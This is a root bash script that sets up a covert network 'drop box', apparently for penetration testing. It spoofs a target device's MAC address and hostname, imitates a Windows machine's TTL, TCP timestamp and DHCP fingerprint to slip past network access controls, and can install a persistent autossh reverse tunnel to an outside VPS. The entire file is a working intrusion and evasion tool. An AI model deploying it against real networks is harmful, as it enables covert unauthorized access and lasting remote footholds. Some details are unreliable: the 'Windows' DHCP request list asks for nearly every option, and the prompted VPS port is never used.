#!/bin/bash
# stealth.sh - Drop box fingerprinting setup
# Run as root: sudo bash stealth.sh

clear
echo "========================================="
echo "  DROP BOX STEALTH CONFIGURATOR"
echo "========================================="
echo

# --- INPUTS ---
read -rp "Target MAC address (e.g., aa:bb:cc:dd:ee:ff): " MAC
read -rp "Target hostname (e.g., laptop-jdoe-01): " HOSTNAME
read -rp "Interface name (default: eth0): " IFACE
IFACE=${IFACE:-eth0}

echo
read -rp "Spoof DHCP as Windows? [Y/n]: " SPOOF_DHCP
SPOOF_DHCP=$(echo $SPOOF_DHCP | tr '[:lower:]' '[:upper:]')
SPOOF_DHCP=${SPOOF_DHCP:-Y}

read -rp "Set TTL to 128 (Windows-like)? [Y/n]: " SPOOF_TTL
SPOOF_TTL=$(echo $SPOOF_TTL | tr '[:lower:]' '[:upper:]')
SPOOF_TTL=${SPOOF_TTL:-Y}

read -rp "Disable TCP timestamps? [Y/n]: " NO_TS
NO_TS=$(echo $NO_TS | tr '[:lower:]' '[:upper:]')
NO_TS=${NO_TS:-Y}

echo
echo "-----------------------------------------"
echo "  APPLYING..."
echo "-----------------------------------------"
echo

# --- 1. MAC ---
echo "[1/5] Setting MAC to $MAC on $IFACE"
ip link set $IFACE down
ip link set $IFACE address $MAC
ip link set $IFACE up

# Verify
CURRENT_MAC=$(ip link show $IFACE | grep ether | awk '{print $2}')
if [[ "$CURRENT_MAC" == "$MAC" ]]; then
    echo "      ✓ MAC set: $CURRENT_MAC"
else
    echo "      ✗ FAILED - got $CURRENT_MAC"
fi

# --- 2. Hostname ---
echo "[2/5] Setting hostname to $HOSTNAME"
hostnamectl set-hostname "$HOSTNAME"
# Also update /etc/hosts to avoid stale entries
sed -i "/^127.0.1.1/d" /etc/hosts
echo "127.0.1.1   $HOSTNAME" >> /etc/hosts
echo "      ✓ Hostname set: $(hostname)"

# --- 3. Sysctl ---
echo "[3/5] Applying sysctl settings"
cat > /etc/sysctl.d/90-stealth.conf << 'EOF'
# Stealth fingerprint settings
EOF

if [[ "$SPOOF_TTL" == "Y" ]]; then
    echo "net.ipv4.ip_default_ttl = 128" >> /etc/sysctl.d/90-stealth.conf
fi
if [[ "$NO_TS" == "Y" ]]; then
    echo "net.ipv4.tcp_timestamps = 0" >> /etc/sysctl.d/90-stealth.conf
fi

sysctl -p /etc/sysctl.d/90-stealth.conf
echo "      ✓ sysctl applied:"
sysctl -p /etc/sysctl.d/90-stealth.conf | sed 's/^/        /'

# --- 4. DHCP Fingerprint ---
if [[ "$SPOOF_DHCP" == "Y" ]]; then
    echo "[4/5] Spoofing DHCP as Windows"
    # Back up original
    cp /etc/dhcpcd.conf /etc/dhcpcd.conf.bak 2>/dev/null

    # Append our settings (don't overwrite existing config)
    cat >> /etc/dhcpcd.conf << 'EOF'

# --- Stealth: Windows DHCP fingerprint ---
vendorclass "MSFT 5.0"
option param_req_list 1,3,6,15,26,28,41,43,44,45,46,47,48,49,51,52,53,54,57,58,59,60,61,66,67,68,70,71,119,121,127,128,129,130,131,132,133,134,135,136,137,138,139,140,141,142,143,144,145,146,147,148,149,150,151,152,153,154,155,156,157,158,159,160,161,162,163,164,165,166,167,168,169,170,171,172,173,174,175,176,177,178,179,180,181,182,183,184,185,186,187,188,189,190,191,192,193,194,195,196,197,198,199,200,201,202,203,204,205,206,207,208,209,210,211,212,213,214,215,216,217,218,219,220,221,222,223,224,225,226,227,228,229,230,231,232,233,234,235,236,237,238,239,240,241,242,243,244,245,246,247,248,249,250,251,252,253,254,255
EOF

    systemctl restart dhcpcd
    sleep 2
    echo "      ✓ DHCP spoofing active (restart dhcpcd applied)"
else
    echo "[4/5] Skipping DHCP spoof"
fi

# --- 5. Autossh (optional) ---
echo
read -rp "Set up autossh reverse tunnel? [y/N]: " SETUP_SSH
SETUP_SSH=$(echo $SETUP_SSH | tr '[:lower:]' '[:upper:]')

if [[ "$SETUP_SSH" == "Y" ]]; then
    echo "[5/5] Configuring autossh"
    read -rp "  VPS hostname/IP: " VPS_HOST
    read -rp "  VPS SSH user: " VPS_USER
    read -rp "  VPS SSH port (default 22): " VPS_PORT
    VPS_PORT=${VPS_PORT:-22}
    read -rp "  Local port to forward (default 4444): " LOCAL_PORT
    LOCAL_PORT=${LOCAL_PORT:-4444}
    read -rp "  Path to SSH private key: " SSH_KEY
    SSH_KEY=${SSH_KEY:-/root/.ssh/id_ed25519}

    # Create a systemd service so it persists across reboots
    cat > /etc/systemd/system/stealth-tunnel.service << EOF
[Unit]
Description=Stealth SSH Reverse Tunnel
After=network-online.target
Wants=network-online.target

[Service]
Type=simple
ExecStart=/usr/bin/autossh -M 0 -N -o "ServerAliveInterval=60" -o "ServerAliveCountMax=3" -o "ExitOnForwardFailure=yes" -i $SSH_KEY -R $LOCAL_PORT:localhost:$LOCAL_PORT $VPS_USER@$VPS_HOST
Restart=always
RestartSec=10

[Install]
WantedBy=multi-user.target
EOF

    systemctl daemon-reload
    systemctl enable stealth-tunnel
    systemctl start stealth-tunnel
    sleep 1
    if systemctl is-active --quiet stealth-tunnel; then
        echo "      ✓ Tunnel running: $VPS_USER@$VPS_HOST:$VPS_PORT → local:$LOCAL_PORT"
    else
        echo "      ✗ Tunnel failed to start. Check: systemctl status stealth-tunnel"
    fi
else
    echo "[5/5] Skipping autossh"
fi

# --- DONE ---
echo
echo "========================================="
echo "  DONE"
echo "========================================="
echo
echo "  MAC:       $(ip link show $IFACE | grep ether | awk '{print $2}')"
echo "  Hostname:  $(hostname)"
echo "  TTL:       $(sysctl -n net.ipv4.ip_default_ttl)"
echo "  Timestamps:$(sysctl -n net.ipv4.tcp_timestamps)"
echo "  DHCP:      $(if [[ "$SPOOF_DHCP" == "Y" ]]; then echo 'Windows spoof'; else echo 'default'; fi)"
echo
echo "  To revert:  sudo bash stealth.sh (re-run with original values)"
echo "  Or:         sudo ip link set $IFACE address <original-mac>"
echo "              sudo hostnamectl set-hostname <original>"
echo "              sudo rm /etc/sysctl.d/90-stealth.conf && sudo sysctl --system"
echo "              sudo cp /etc/dhcpcd.conf.bak /etc/dhcpcd.conf && sudo systemctl restart dhcpcd"   
